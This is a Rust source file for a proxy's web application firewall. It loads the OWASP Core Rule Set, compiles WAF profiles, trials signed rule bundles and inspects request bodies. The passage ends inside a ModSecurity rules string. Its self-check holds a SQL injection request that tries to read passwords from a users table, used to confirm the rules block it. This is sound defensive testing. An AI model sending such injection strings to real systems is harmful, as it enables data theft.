//! Web application firewall, built only with the `waf` feature: the OWASP
//! Core Rule Set, run by zentinel-modsec on the requests of the route rules
//! the controller gives a WAF profile (WAFPolicy).
//!
//! - `GW_WAF_CRS_DIR`: where the Core Rule Set is, with `crs-setup.conf`
//!   and `rules/`; [`CRS_DIR`] unless set.
//!
//! Each profile (paranoia level, technologies, exclusions, mode) is
//! compiled once, when a configuration first names it, on the xDS thread
//! before the configuration is used; later configurations reuse it. A rule
//! whose profile did not compile is answered 503: a request is never
//! forwarded with fewer rules than its policy asks for.
//!
//! The rules can change while the proxy runs: [`crate::waf_bundle`] fetches
//! signed ones and hands them to [`try_out`], which compiles every profile
//! with them and compares their verdicts with those of the rules in force
//! ([`compare`]), and to [`enforce`], which puts them in force. A request
//! uses one set of rules from start to end.
//!
//! A panic in the rules engine is caught where the engine is called: one
//! while compiling a profile leaves that profile out (its rules are answered
//! 503, as any profile that did not compile), and one while inspecting a
//! request is [`Verdict::Failed`] for that request. Neither reaches the xDS
//! thread or a worker thread, so routes without a profile never notice.
//!
//! What is inspected: the request line, the headers and a body of at most
//! [`BODY_LIMIT`], whether it says its length or not (chunked). The body is
//! read before the request is forwarded, so the backend gets nothing of a
//! request the rules deny. Responses are not inspected.
//!
//! A body that says it is longer is answered 413, or, when the profile
//! passes large bodies, goes to the backend uninspected (its headers and
//! arguments are still inspected), as AWS WAF and the other cloud WAFs can
//! do past their limits. A body of unknown length that turns out longer is
//! answered 413 either way: Pingora keeps only [`BODY_LIMIT`] of a body it
//! has read, so it could not forward the rest. DetectionOnly reads no body
//! of unknown length, as it must forward whatever it gets, and passes large
//! bodies. A gRPC body is read only when it says its length and fits: a
//! stream need not end before the backend answers.

use std::collections::{BTreeMap, HashMap};
use std::fmt::Write as _;
use std::net::SocketAddr;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicUsize, Ordering::Relaxed};
use std::sync::mpsc::{Sender, channel};
use std::sync::{Arc, LazyLock, Mutex, MutexGuard, Weak};
use std::time::{Duration, Instant};

use arc_swap::ArcSwapOption;
use bytes::Bytes;
use gw_model::v1alpha1::{HttpRouteTable, WafExclusion, WafProfile, WafScope, WafTechnology};
use log::{debug, error, info, log_enabled, warn};
use pingora::prelude::*;
use zentinel_modsec::engine::phase::Phase;
use zentinel_modsec::engine::ruleset::CompiledRule;
use zentinel_modsec::parser::OperatorName;
use zentinel_modsec::{ModSecurity, Transaction};

use crate::limit;
use crate::metrics::{METRICS, labels};

/// The longest body the rules see: what Pingora keeps of a request body to
/// send it again, and so what it can still forward after reading it.
pub const BODY_LIMIT: usize = 64 * 1024;

/// Where the proxy image has the Core Rule Set.
pub const CRS_DIR: &str = "/usr/share/krust-gateway/crs";

/// The Core Rule Set's tags for each technology. A rule with some of these
/// tags runs when one of its technologies is listed.
const TECHNOLOGY_TAGS: &[(WafTechnology, &[&str])] = &[
    (WafTechnology::Sql, &["attack-sqli"]),
    (WafTechnology::Php, &["language-php"]),
    (WafTechnology::Java, &["language-java"]),
    (WafTechnology::Nodejs, &["platform-nodejs", "language-javascript"]),
    (WafTechnology::Unix, &["platform-unix", "language-shell"]),
    (WafTechnology::Windows, &["platform-windows", "language-powershell"]),
];

/// Scope RCE leaves out the rules with these tags: those against protocol
/// abuse, file inclusion, SQL injection, XSS, session fixation and
/// scanners. Left are the rules against command, PHP, Java and generic code
/// injection (932, 933, 934, 944) and the anomaly scoring.
const RCE_OUT_TAGS: &[&str] = &[
    "attack-protocol",
    "attack-multipart-header",
    "attack-deprecated-header",
    "attack-lfi",
    "attack-rfi",
    "attack-xss",
    "attack-sqli",
    "attack-fixation",
    "attack-reputation-scanner",
    "attack-generic",
];

/// Rules with those tags that scope RCE keeps, as they stop RCE exploits:
/// 920420, a content type not allowed (Java serialized objects; not
/// PHPUnit's `eval-stdin.php` sent as text/plain, which is allowed), and
/// 930100/930110, path traversal (NemesIIS, CVE-2026-142748). With them
/// 3.3% of the clean requests in the measurements of docs/design/waf.md
/// are denied, against 2.5% without: 920420's doing, 930100 and 930110
/// denied none.
const RCE_KEEP: &[u32] = &[920420, 930100, 930110];

/// The content types allowed: CRS's, and text/plain, which browsers'
/// beacons (`navigator.sendBeacon`) send. Scope All reads such a body
/// ([`FALSE_POSITIVE_RULES`]); scope RCE does not, as that denied 6.4% of
/// clean requests instead of 4.5%.
const CONTENT_TYPES: &str = "|application/x-www-form-urlencoded| |multipart/form-data| |text/xml| |application/xml| |application/soap+xml| |application/json| |text/plain|";

/// One compiled profile.
pub struct Waf {
    engine: ModSecurity,
    /// Matches are logged, and the request goes on.
    pub detection_only: bool,
    /// A body that says it is longer than [`BODY_LIMIT`] is forwarded
    /// uninspected instead of answered 413.
    pass_large_bodies: bool,
}

/// What the rules decided.
#[derive(Debug, PartialEq, Eq)]
pub enum Verdict {
    Pass,
    /// The rules engine panicked: the request was not fully inspected.
    Failed,
    /// Answer with this status, or close the connection when `drop` is set.
    Deny { status: u16, drop: bool, rules: Vec<String> },
    /// The body is longer than the rules can see: answer 413.
    TooLarge,
}

/// What the rules made of a request.
pub struct Inspection {
    pub verdict: Verdict,
    /// The rules that matched, by ID, each once, in the order they matched:
    /// with the Core Rule Set, those that added to the anomaly score and the
    /// one that compared it with the threshold (949110).
    pub matched: Vec<String>,
    /// Why the request's body went to the backend uninspected, if it did:
    /// "too_large" (over [`BODY_LIMIT`]) or "unknown_length" (DetectionOnly,
    /// or a gRPC stream).
    pub body_skipped: Option<&'static str>,
    /// Time spent running the rules, not waiting for the body.
    pub engine_time: Duration,
    /// Every rule ran: the request was not denied by its headers alone, nor
    /// left for its body's length or a panic.
    complete: bool,
    /// The body was read, and is in Pingora's buffer.
    body_read: bool,
}

/// A profile that some configuration names, compiled with the rules in force
/// and, while others are tried out, with those too. Configurations share it,
/// so new rules reach every one of them.
pub struct Slot {
    profile: WafProfile,
    /// None when it did not compile.
    active: ArcSwapOption<Waf>,
    trial: ArcSwapOption<Waf>,
}

impl Slot {
    /// The profile with the rules in force.
    pub fn active(&self) -> Option<Arc<Waf>> {
        self.active.load_full()
    }

    /// The profile with the rules being tried out, if any are and there was
    /// memory for them.
    pub fn trial(&self) -> Option<Arc<Waf>> {
        self.trial.load_full()
    }

    fn compile(&self, crs: &Crs) -> Result<Arc<Waf>, String> {
        // Patterns are compiled when they are first used: the probe does
        // that here rather than on the first requests.
        caught(|| Waf::compile(&self.profile, crs).and_then(|w| w.probe().map(|_| w)))
            .map_err(|e| format!("waf profile {}: {e}", self.profile.name))
    }

    /// An error if the profile works with the rules in force and would not
    /// with these: its routes would be answered 503.
    fn compiles(&self, crs: &Crs) -> Result<(), String> {
        match caught(|| Waf::compile(&self.profile, crs).map(drop)) {
            Err(e) if self.active.load().is_some() => Err(format!("waf profile {}: {e}", self.profile.name)),
            _ => Ok(()),
        }
    }
}

/// The profiles of a configuration, by name.
#[derive(Default)]
pub struct Profiles(HashMap<String, Arc<Slot>>);

impl Profiles {
    /// Compiles the profiles the tables name that `previous` does not have.
    /// One that does not compile is logged, and tried again with the next
    /// configuration or rules.
    pub fn build(tables: &[HttpRouteTable], previous: &Profiles) -> Profiles {
        // Held until the profiles are registered, so that none misses rules
        // that change meanwhile.
        let mut rules = rule_sets();
        let named = tables.iter().flat_map(|t| &t.rules).any(|r| r.waf.is_some());
        // Not read, nor its absence logged, until a profile needs it.
        let active = if named { rules.active() } else { Err(String::new()) };
        let trial = rules.trial.clone();
        let out = Self::build_with(
            tables,
            previous,
            |p| active.as_ref().map_err(Clone::clone).and_then(|crs| Waf::compile(p, crs)),
            trial.as_ref().map(|crs| |p: &WafProfile| Waf::compile(p, crs)),
            limit::trial_fits,
        );
        rules.live.retain(|s| s.strong_count() > 0);
        for slot in out.0.values() {
            if !rules.live.iter().any(|s| std::ptr::eq(s.as_ptr(), Arc::as_ptr(slot))) {
                rules.live.push(Arc::downgrade(slot));
            }
        }
        out
    }

    fn build_with(
        tables: &[HttpRouteTable],
        previous: &Profiles,
        compile: impl Fn(&WafProfile) -> Result<Arc<Waf>, String>,
        compile_trial: Option<impl Fn(&WafProfile) -> Result<Arc<Waf>, String>>,
        trial_fits: impl Fn(usize) -> bool,
    ) -> Profiles {
        let log = |p: &WafProfile, e: &String| error!("waf profile {}: {e}", p.name);
        let mut out = HashMap::new();
        for p in tables.iter().flat_map(|t| &t.rules).filter_map(|r| r.waf.as_ref()) {
            if out.contains_key(&p.name) {
                continue;
            }
            let slot = previous.0.get(&p.name).cloned().unwrap_or_else(|| {
                Arc::new(Slot { profile: p.clone(), active: ArcSwapOption::empty(), trial: ArcSwapOption::empty() })
            });
            if slot.active.load().is_none() {
                slot.active.store(caught(|| compile(p)).inspect_err(|e| log(p, e)).ok());
            }
            out.insert(p.name.clone(), slot);
        }
        // After every profile has its rules in force, which come first when
        // memory is short.
        if let Some(compile) = &compile_trial {
            for slot in out.values() {
                if slot.trial.load().is_none() && trial_fits(compiled(out.values()) + 1) {
                    slot.trial.store(caught(|| compile(&slot.profile)).inspect_err(|e| log(&slot.profile, e)).ok());
                }
            }
        }
        Profiles(out)
    }

    pub fn get(&self, name: &str) -> Option<&Arc<Slot>> {
        self.0.get(name)
    }

    /// How many sets of compiled rules the profiles hold.
    pub fn compiled(&self) -> usize {
        compiled(self.0.values())
    }
}

fn compiled<'a>(slots: impl Iterator<Item = &'a Arc<Slot>>) -> usize {
    slots.map(|s| usize::from(s.active.load().is_some()) + usize::from(s.trial.load().is_some())).sum()
}

/// The rules the profiles are compiled with.
#[derive(Default)]
struct RuleSets {
    /// The rules in force; None until they are needed.
    active: Option<Arc<Crs>>,
    /// Rules being tried out.
    trial: Option<Arc<Crs>>,
    /// The profiles of every configuration in use.
    live: Vec<Weak<Slot>>,
}

fn rule_sets() -> MutexGuard<'static, RuleSets> {
    static RULES: LazyLock<Mutex<RuleSets>> = LazyLock::new(Mutex::default);
    RULES.lock().unwrap_or_else(|e| e.into_inner())
}

impl RuleSets {
    /// The rules in force: the image's, unless others were put in force.
    fn active(&mut self) -> Result<Arc<Crs>, String> {
        if let Some(crs) = &self.active {
            return Ok(crs.clone());
        }
        let crs = Arc::new(Crs::read(&image_dir())?);
        info!("waf: Core Rule Set in {}, {} rules for some technology", crs.dir.display(), crs.technologies.len());
        self.active = Some(crs.clone());
        self.report();
        Ok(crs)
    }

    fn slots(&self) -> Vec<Arc<Slot>> {
        self.live.iter().filter_map(Weak::upgrade).collect()
    }

    /// Puts `crs` in force for the live profiles, one after the other, so
    /// that only one of them is in memory twice. On an error the rules in
    /// force stay for all of them.
    fn enforce(&mut self, crs: &Arc<Crs>) -> Result<(), String> {
        let tried = self.trial.as_ref().is_some_and(|t| Arc::ptr_eq(t, crs));
        let (ready, rest): (Vec<_>, Vec<_>) = self.slots().into_iter().partition(|s| tried && s.trial.load().is_some());
        // Whether they all compile, before any changes.
        for slot in &rest {
            slot.compiles(crs)?;
        }
        if !tried {
            self.end_trial();
        }
        for slot in &ready {
            slot.active.store(slot.trial.swap(None));
        }
        for (i, slot) in rest.iter().enumerate() {
            match slot.compile(crs) {
                Ok(waf) => slot.active.store(Some(waf)),
                Err(_) if slot.active.load().is_none() => {}
                // Only for a panic in the probe, which `check` ran without one.
                Err(e) => {
                    if let Some(old) = &self.active {
                        for s in ready.iter().chain(&rest[..i]) {
                            match s.compile(old) {
                                Ok(waf) => s.active.store(Some(waf)),
                                Err(e) => error!("{e}: it keeps the new rules"),
                            }
                        }
                    }
                    return Err(e);
                }
            }
        }
        Ok(())
    }

    /// Compiles `crs` next to the rules in force, for as many profiles as
    /// the container's memory limit has room for.
    fn try_out(&mut self, crs: &Arc<Crs>) -> Result<(), String> {
        self.try_out_with(crs, limit::trial_fits)
    }

    fn try_out_with(&mut self, crs: &Arc<Crs>, fits: impl Fn(usize) -> bool) -> Result<(), String> {
        let slots = self.slots();
        for slot in &slots {
            slot.compiles(crs)?;
        }
        self.end_trial();
        let mut tried = 0;
        for slot in &slots {
            if fits(compiled(slots.iter()) + 1) {
                slot.trial.store(slot.compile(crs).ok());
                tried += 1;
            }
        }
        if tried < slots.len() {
            warn!(
                "waf: the new rules are tried out for {tried} of {} profiles: the memory limit has no room for more. \
                 The others get them untried when the trial is over",
                slots.len()
            );
        }
        Ok(())
    }

    /// Drops the rules being tried out.
    fn end_trial(&mut self) {
        self.trial = None;
        for slot in self.slots() {
            slot.trial.store(None);
        }
    }

    /// Tells the metrics which rules there are, and the in-flight limit how
    /// much memory they take.
    fn report(&self) {
        let sets = [("active", &self.active), ("trial", &self.trial)];
        METRICS.set_waf_rule_sets(
            sets.into_iter()
                .filter_map(|(state, crs)| {
                    let crs = crs.as_ref()?;
                    let source = if crs.extracted.is_some() { "bundle" } else { "image" };
                    Some((labels(&[("state", state), ("source", source), ("version", &crs.version)]), crs.created))
                })
                .collect(),
        );
        limit::set_waf_profiles(compiled(self.slots().iter()));
    }
}

/// Compiles every profile with `crs` next to the rules in force, for
/// [`compare`]. On an error nothing changes.
pub fn try_out(crs: Arc<Crs>) -> Result<(), String> {
    let mut rules = rule_sets();
    let done = rules.try_out(&crs);
    if done.is_ok() {
        rules.trial = Some(crs);
    }
    rules.report();
    done
}

/// Puts `crs` in force for every profile, and ends a trial. On an error
/// nothing changes.
pub fn enforce(crs: Arc<Crs>) -> Result<(), String> {
    let mut rules = rule_sets();
    let done = rules.enforce(&crs);
    if done.is_ok() {
        rules.end_trial();
        rules.active = Some(crs);
    }
    rules.report();
    done
}

/// Ends a trial without putting its rules in force.
pub fn drop_trial() {
    let mut rules = rule_sets();
    rules.end_trial();
    rules.report();
}

/// Whether rules do what any must, before they are used at all: every
/// pattern can match, a plain request passes, and a SQL injection does not.
/// Compiling them does not show that they deny everything, or nothing.
pub fn check(crs: &Crs) -> Result<(), String> {
    let profile = WafProfile { name: "check".into(), paranoia_level: 1, ..Default::default() };
    caught(|| {
        let waf = Waf::compile(&profile, crs)?;
        if let Some(id) = waf.dead_rule() {
            return Err(format!("rule {id}: a regular expression the engine cannot compile"));
        }
        let [plain, attack] = waf.probe()?;
        if plain != Verdict::Pass {
            return Err("the rules deny a plain request".into());
        }
        if !matches!(attack, Verdict::Deny { .. }) {
            return Err("the rules let a SQL injection through".into());
        }
        Ok(())
    })
}

/// A request to run the rules being tried out on.
struct Compared {
    waf: Arc<Waf>,
    req: RequestHeader,
    original: Option<http::Uri>,
    client: Option<SocketAddr>,
    port: u16,
    body: Option<Bytes>,
    denied: bool,
}

/// Requests waiting for [`compare`]'s thread; at most [`MAX_COMPARED`].
static COMPARED: AtomicUsize = AtomicUsize::new(0);
const MAX_COMPARED: usize = 64;
/// How long that thread rests after a request, times what it took: rules
/// being tried out take at most a tenth of a core, whatever the traffic.
const COMPARE_REST: u32 = 9;

/// Runs the rules being tried out on a request that those in force have
/// decided, on a thread of its own: the request does not wait for it, and
/// nothing comes of it but metrics and log lines. While that thread is busy
/// requests are left out.
pub fn compare(waf: Arc<Waf>, session: &Session, port: u16, original: Option<&http::Uri>, i: &Inspection) {
    static QUEUE: LazyLock<Sender<Compared>> = LazyLock::new(|| {
        let (tx, rx) = channel::<Compared>();
        std::thread::Builder::new()
            .name("waf-trial".into())
            .spawn(move || {
                for c in rx {
                    let start = Instant::now();
                    c.run();
                    let took = start.elapsed();
                    drop(c);
                    COMPARED.fetch_sub(1, Relaxed);
                    std::thread::sleep(took * COMPARE_REST);
                }
            })
            .expect("thread to try out WAF rules");
        tx
    });
    // Rules in force that stopped at the headers left the body unread: what
    // others would have made of the request is not known.
    if !i.complete {
        return;
    }
    if COMPARED.fetch_add(1, Relaxed) >= MAX_COMPARED {
        COMPARED.fetch_sub(1, Relaxed);
        return;
    }
    let compared = Compared {
        waf,
        req: session.req_header().clone(),
        original: original.cloned(),
        client: session.client_addr().and_then(|a| a.as_inet()).copied(),
        port,
        body: i.body_read.then(|| session.as_ref().get_retry_buffer()).flatten(),
        denied: matches!(i.verdict, Verdict::Deny { .. }),
    };
    // The thread lives as long as the process.
    let _ = QUEUE.send(compared);
}

impl Compared {
    fn run(&self) {
        let run = || self.waf.run(&self.req, self.original.as_ref(), self.client, self.port, self.body.as_deref());
        let result = match guarded(run) {
            None => "error",
            Some((Verdict::Deny { .. }, rules)) if !self.denied => {
                info!("waf trial: would newly deny {} {}: rules {}", self.req.method, self.req.uri.path(), rules.join(","));
                "newly_denied"
            }
            Some((Verdict::Pass, _)) if self.denied => {
                info!("waf trial: would no longer deny {} {}", self.req.method, self.req.uri.path());
                "no_longer_denied"
            }
            Some(_) => "same",
        };
        METRICS.waf_trial_requests.with(&labels(&[("result", result)])).inc();
    }
}

/// The Core Rule Set on disk.
pub struct Crs {
    dir: PathBuf,
    /// Set for rules from a bundle: their directory, deleted with this.
    extracted: Option<Extracted>,
    /// What the metrics call it: the Core Rule Set's version for the
    /// image's, the publisher's for a bundle.
    version: String,
    /// When its bundle was signed, in seconds since the epoch; 0 for the
    /// image's.
    created: u64,
    /// The technologies of each rule that has some.
    technologies: BTreeMap<u32, Vec<WafTechnology>>,
    /// The rules scope RCE leaves out.
    rce_out: Vec<u32>,
    /// Whether `unicode.mapping` is there, ModSecurity's code page map:
    /// `urlDecodeUni` needs it to map `%uff0e` to `.`, as ModSecurity does.
    unicode_map: bool,
}

/// A directory that is deleted when its rules are no longer used: the
/// engine reads files only while it compiles.
pub struct Extracted(pub PathBuf);

impl Drop for Extracted {
    fn drop(&mut self) {
        if let Err(e) = std::fs::remove_dir_all(&self.0) {
            warn!("waf: delete {}: {e}", self.0.display());
        }
    }
}

/// Where the proxy image has its rules.
pub fn image_dir() -> PathBuf {
    std::env::var_os("GW_WAF_CRS_DIR").map_or_else(|| CRS_DIR.into(), PathBuf::from)
}

/// The Core Rule Set version of a directory of rules, as
/// build/fetch-crs.sh writes it.
pub fn crs_version(dir: &Path) -> Option<String> {
    std::fs::read_to_string(dir.join("VERSION")).ok().map(|v| v.trim().to_string())
}

impl Crs {
    /// The rules of a bundle, written to `dir`.
    pub fn from_bundle(dir: Extracted, version: String, created: u64) -> Result<Crs, String> {
        let mut crs = Crs::read(&dir.0)?;
        crs.extracted = Some(dir);
        crs.version = version;
        crs.created = created;
        Ok(crs)
    }

    fn read(dir: &Path) -> Result<Crs, String> {
        let rules = dir.join("rules");
        let mut technologies = BTreeMap::new();
        let mut rce_out = Vec::new();
        let entries = std::fs::read_dir(&rules).map_err(|e| format!("{}: {e}", rules.display()))?;
        for entry in entries {
            let path = entry.map_err(|e| format!("{}: {e}", rules.display()))?.path();
            let name = path.file_name().and_then(|n| n.to_str()).unwrap_or_default();
            if name.starts_with("REQUEST-") && name.ends_with(".conf") {
                let text = std::fs::read_to_string(&path).map_err(|e| format!("{}: {e}", path.display()))?;
                technologies.extend(rule_technologies(&text));
                rce_out.extend(rce_removed(&text));
            }
        }
        if technologies.is_empty() {
            return Err(format!("{}: no Core Rule Set rules", rules.display()));
        }
        let unicode_map = dir.join("unicode.mapping").is_file();
        if !unicode_map {
            warn!("waf: no unicode.mapping in {}: %u escapes of full-width characters are not mapped", dir.display());
        }
        rce_out.sort_unstable();
        let version = crs_version(dir).unwrap_or_else(|| "unknown".into());
        Ok(Crs { dir: dir.to_path_buf(), extracted: None, version, created: 0, technologies, rce_out, unicode_map })
    }
}

/// The technologies of each rule of a rules file that has some tag of
/// [`TECHNOLOGY_TAGS`].
fn rule_technologies(text: &str) -> Vec<(u32, Vec<WafTechnology>)> {
    rule_tags(text)
        .into_iter()
        .filter_map(|(id, tags)| {
            let mut techs = Vec::new();
            for tag in tags {
                for (tech, names) in TECHNOLOGY_TAGS {
                    if names.contains(&tag.as_str()) && !techs.contains(tech) {
                        techs.push(*tech);
                    }
                }
            }
            (!techs.is_empty()).then_some((id, techs))
        })
        .collect()
}

/// The rules of a rules file that scope RCE leaves out.
fn rce_removed(text: &str) -> Vec<u32> {
    rule_tags(text)
        .into_iter()
        .filter(|(id, tags)| !RCE_KEEP.contains(id) && tags.iter().any(|t| RCE_OUT_TAGS.contains(&t.as_str())))
        .map(|(id, _)| id)
        .collect()
}

/// The tags of each rule of a rules file.
fn rule_tags(text: &str) -> Vec<(u32, Vec<String>)> {
    let mut out = Vec::new();
    // A directive goes on while its lines end with a backslash.
    let mut directive = String::new();
    for line in text.lines() {
        let line = line.trim();
        if let Some(part) = line.strip_suffix('\\') {
            directive.push_str(part);
            directive.push(' ');
            continue;
        }
        directive.push_str(line);
        let d = std::mem::take(&mut directive);
        if !d.starts_with("SecRule") && !d.starts_with("SecAction") {
            continue;
        }
        let Some(id) = action(&d, "id:").and_then(|v| v.parse().ok()) else {
            continue; // the rest of a chain: its first rule has the tags
        };
        let mut tags = Vec::new();
        let mut rest = d.as_str();
        while let Some(i) = rest.find("tag:'") {
            rest = &rest[i + 5..];
            tags.push(rest[..rest.find('\'').unwrap_or(rest.len())].to_string());
        }
        out.push((id, tags));
    }
    out
}

/// The value of an action such as `id:942100` in a directive.
fn action<'a>(d: &'a str, name: &str) -> Option<&'a str> {
    let i = d.match_indices(name).map(|(i, _)| i).find(|&i| i > 0 && matches!(d.as_bytes()[i - 1], b'"' | b',' | b' '))?;
    let v = &d[i + name.len()..];
    Some(&v[..v.find(|c: char| !c.is_ascii_digit()).unwrap_or(v.len())])
}

impl Waf {
    fn compile(p: &WafProfile, crs: &Crs) -> Result<Arc<Waf>, String> {
        let rules = directives(p, crs)?;
        let engine = ModSecurity::from_string(&rules).map_err(|e| e.to_string())?;
        info!("waf profile {}: {} rules, paranoia level {}", p.name, engine.rule_count(), p.paranoia_level);
        Ok(Arc::new(Waf {
            engine,
            detection_only: p.detection_only,
            pass_large_bodies: p.pass_large_bodies || p.detection_only,
        }))
    }

    #[cfg(test)]
    fn from_rules(rules: &str) -> Self {
        Waf { engine: ModSecurity::from_string(rules).expect("rules"), detection_only: false, pass_large_bodies: false }
    }

    /// Runs the rules on the request, reading its body when [`BODY_LIMIT`]
    /// allows. A body that was read is forwarded from Pingora's buffer.
    /// `original` is the request target before the proxy normalized its
    /// path, if it did: the rules see that one.
    pub async fn inspect(&self, session: &mut Session, port: u16, original: Option<&http::Uri>) -> Result<Inspection> {
        let client = session.client_addr().and_then(|a| a.as_inet()).copied();
        let start = Instant::now();
        let failed = |session: &Session, engine_time| {
            let req = session.req_header();
            warn!("waf: the rules engine panicked on {} {}", req.method, req.uri.path());
            Ok(Inspection { verdict: Verdict::Failed, matched: Vec::new(), body_skipped: None, engine_time, complete: false, body_read: false })
        };
        let Some((mut tx, early)) = guarded(|| {
            let tx = self.head(session.req_header(), original, client, port);
            let early = verdict(&tx);
            (tx, early)
        }) else {
            return failed(session, start.elapsed());
        };
        let mut engine_time = start.elapsed();
        if let Some(verdict) = early {
            log_matches(&tx);
            return Ok(Inspection { verdict, matched: matched(&tx), body_skipped: None, engine_time, complete: false, body_read: false });
        }
        let req = session.req_header();
        let length = req
            .headers
            .get(http::header::CONTENT_LENGTH)
            .and_then(|v| v.to_str().ok())
            .and_then(|v| v.parse::<usize>().ok());
        let grpc = req
            .headers
            .get(http::header::CONTENT_TYPE)
            .and_then(|v| v.to_str().ok())
            .is_some_and(|v| v.get(..16).is_some_and(|p| p.eq_ignore_ascii_case("application/grpc")));
        let mut body_skipped = None;
        let mut body_read = false;
        if !session.as_mut().is_body_empty() {
            let read = match length {
                Some(l) if l <= BODY_LIMIT => true,
                Some(_) if self.pass_large_bodies || grpc => {
                    body_skipped = Some("too_large");
                    false
                }
                Some(_) => return Ok(too_large(engine_time)),
                None if self.detection_only || grpc => {
                    body_skipped = Some("unknown_length");
                    false
                }
                None => true,
            };
            if read {
                body_read = true;
                session.as_mut().enable_retry_buffering();
                // After a panic the rest of the body is still read, so
                // that all of it is in the buffer to forward.
                let mut panicked = false;
                let mut total = 0;
                while let Some(chunk) = session.read_request_body().await? {
                    // Only a body of unknown length can get here: Pingora
                    // stops a longer one at its Content-Length.
                    total += chunk.len();
                    if total > BODY_LIMIT {
                        return Ok(too_large(engine_time));
                    }
                    if panicked {
                        continue;
                    }
                    let start = Instant::now();
                    match guarded(|| tx.append_request_body(&chunk)) {
                        Some(r) => r.or_err(ErrorType::InternalError, "waf body")?,
                        None => panicked = true,
                    }
                    engine_time += start.elapsed();
                }
                if panicked {
                    return failed(session, engine_time);
                }
            }
        }
        let start = Instant::now();
        let Some(verdict) = guarded(|| body(&mut tx)) else {
            return failed(session, engine_time + start.elapsed());
        };
        engine_time += start.elapsed();
        Ok(Inspection { verdict, matched: matched(&tx), body_skipped, engine_time, complete: true, body_read })
    }

    /// A rule whose pattern is not one, or uses what the engine's regular
    /// expressions do not have (look-around, back-references). The engine
    /// loads it as a rule that never matches, and only logs that.
    fn dead_rule(&self) -> Option<&str> {
        let rules = Phase::ALL.iter().flat_map(|&p| self.engine.ruleset().rules_for_phase(p));
        let dead = |r: &&CompiledRule| {
            r.operator_spec.name == OperatorName::Rx && !r.operand_has_macro && r.operator.name() == "noMatch"
        };
        // The later rules of a chain have no ID.
        rules.into_iter().find(dead).map(|r| r.id.as_deref().unwrap_or("in a chain"))
    }

    /// The verdicts on a plain request and on a SQL injection.
    fn probe(&self) -> Result<[Verdict; 2], String> {
        let verdict = |target: &str| -> Result<Verdict, String> {
            let mut req = RequestHeader::build("GET", target.as_bytes(), None).map_err(|e| e.to_string())?;
            for (n, v) in [("host", "www.example.com"), ("user-agent", "Mozilla/5.0"), ("accept", "*/*"), ("cookie", "id=a1")] {
                req.insert_header(n, v).map_err(|e| e.to_string())?;
            }
            Ok(self.run(&req, None, None, 80, None).0)
        };
        Ok([verdict("/products?category=books")?, verdict("/?id=1%20UNION%20SELECT%20password%20FROM%20users--")?])
    }

    /// Runs the rules on a request whose body, if they are to see it, is
    /// at hand: the verdict, and the rules that matched.
    fn run(
        &self,
        req: &RequestHeader,
        original: Option<&http::Uri>,
        client: Option<SocketAddr>,
        port: u16,
        data: Option<&[u8]>,
    ) -> (Verdict, Vec<String>) {
        let mut tx = self.head(req, original, client, port);
        if let Some(v) = verdict(&tx) {
            return (v, matched(&tx));
        }
        if let Some(data) = data
            && tx.append_request_body(data).is_err()
        {
            return (Verdict::Failed, Vec::new());
        }
        let v = body(&mut tx);
        (v, matched(&tx))
    }

    /// Phase 1: the request line and headers.
    fn head(&self, req: &RequestHeader, original: Option<&http::Uri>, client: Option<SocketAddr>, port: u16) -> Transaction {
        let mut tx = self.engine.new_transaction();
        if let Some(c) = client {
            tx.set_client_addr(&c.ip().to_string(), c.port());
        }
        tx.set_server_addr("0.0.0.0", port);
        let target = original.unwrap_or(&req.uri).path_and_query().map_or("/", |p| p.as_str());
        let version = match req.version {
            http::Version::HTTP_2 => "HTTP/2.0",
            http::Version::HTTP_10 => "HTTP/1.0",
            _ => "HTTP/1.1",
        };
        // Errors here are the engine's own, about input it could not take:
        // the rules then see less, as with a body that is too long.
        let _ = tx.process_uri_bytes(target.as_bytes(), req.method.as_str().as_bytes(), version.as_bytes());
        // An HTTP/2 request names its host in :authority, not in a header.
        if !req.headers.contains_key(http::header::HOST)
            && let Some(a) = req.uri.authority()
        {
            let _ = tx.add_request_header("Host", a.as_str());
        }
        for (name, value) in &req.headers {
            let _ = tx.add_request_header_bytes(name.as_str().as_bytes(), value.as_bytes());
        }
        let _ = tx.process_request_headers();
        tx
    }
}

fn too_large(engine_time: Duration) -> Inspection {
    Inspection { verdict: Verdict::TooLarge, matched: Vec::new(), body_skipped: None, engine_time, complete: false, body_read: false }
}

/// Phase 2: the body, if it was appended, and the arguments.
fn body(tx: &mut Transaction) -> Verdict {
    let _ = tx.process_request_body();
    log_matches(tx);
    verdict(tx).unwrap_or(Verdict::Pass)
}

/// Runs a call into the rules engine; None if it panicked. The engine is
/// young (see docs/design/waf.md): a bug in it costs the request or the
/// profile it was working on, not the thread that called it.
fn guarded<T>(f: impl FnOnce() -> T) -> Option<T> {
    std::panic::catch_unwind(std::panic::AssertUnwindSafe(f)).ok()
}

/// [`guarded`], with a panic as an error like any other.
fn caught<T>(f: impl FnOnce() -> Result<T, String>) -> Result<T, String> {
    guarded(f).unwrap_or_else(|| Err("the rules engine panicked".into()))
}

/// The IDs of the rules that matched, each once, in order.
fn matched(tx: &Transaction) -> Vec<String> {
    let mut ids: Vec<String> = Vec::new();
    for id in tx.messages().iter().filter_map(|m| m.rule_id.as_ref()) {
        if !ids.contains(id) {
            ids.push(id.clone());
        }
    }
    ids
}

/// Every rule that matched, as ModSecurity logs it, at debug level
/// (`RUST_LOG=gw_proxy::waf=debug`): what to read when tuning exclusions,
/// and what the Core Rule Set's regression tests check.
fn log_matches(tx: &Transaction) {
    if log_enabled!(log::Level::Debug) {
        for m in tx.messages() {
            debug!("waf match {}", m.log_line());
        }
    }
}

fn verdict(tx: &Transaction) -> Option<Verdict> {
    let i = tx.intervention()?;
    let status = if (400..600).contains(&i.status) { i.status } else { 403 };
    Some(Verdict::Deny { status, drop: i.drop_connection, rules: i.rule_ids.clone() })
}

/// A body the engine could not read as its Content-Type says, or that a
/// backend may read otherwise: the other rules saw only part of it, or none,
/// so passing it on would be a way around them. The rules and their IDs are
/// those of ModSecurity's modsecurity.conf-recommended, which the Core Rule
/// Set expects to be loaded with it; an exclusion can name them. Its 200007
/// is left out: it is for engines that stop at the 1,000th argument, and this
/// one reads every field of a form.
const BODY_RULES: &str = r#"
SecRule REQBODY_ERROR "!@eq 0" "id:200002,phase:2,t:none,log,deny,status:400,msg:'Failed to parse request body.',logdata:'%{reqbody_error_msg}',severity:2"
SecRule MULTIPART_STRICT_ERROR "!@eq 0" "id:200003,phase:2,t:none,log,deny,status:400,msg:'Multipart request body failed strict validation.',severity:2"
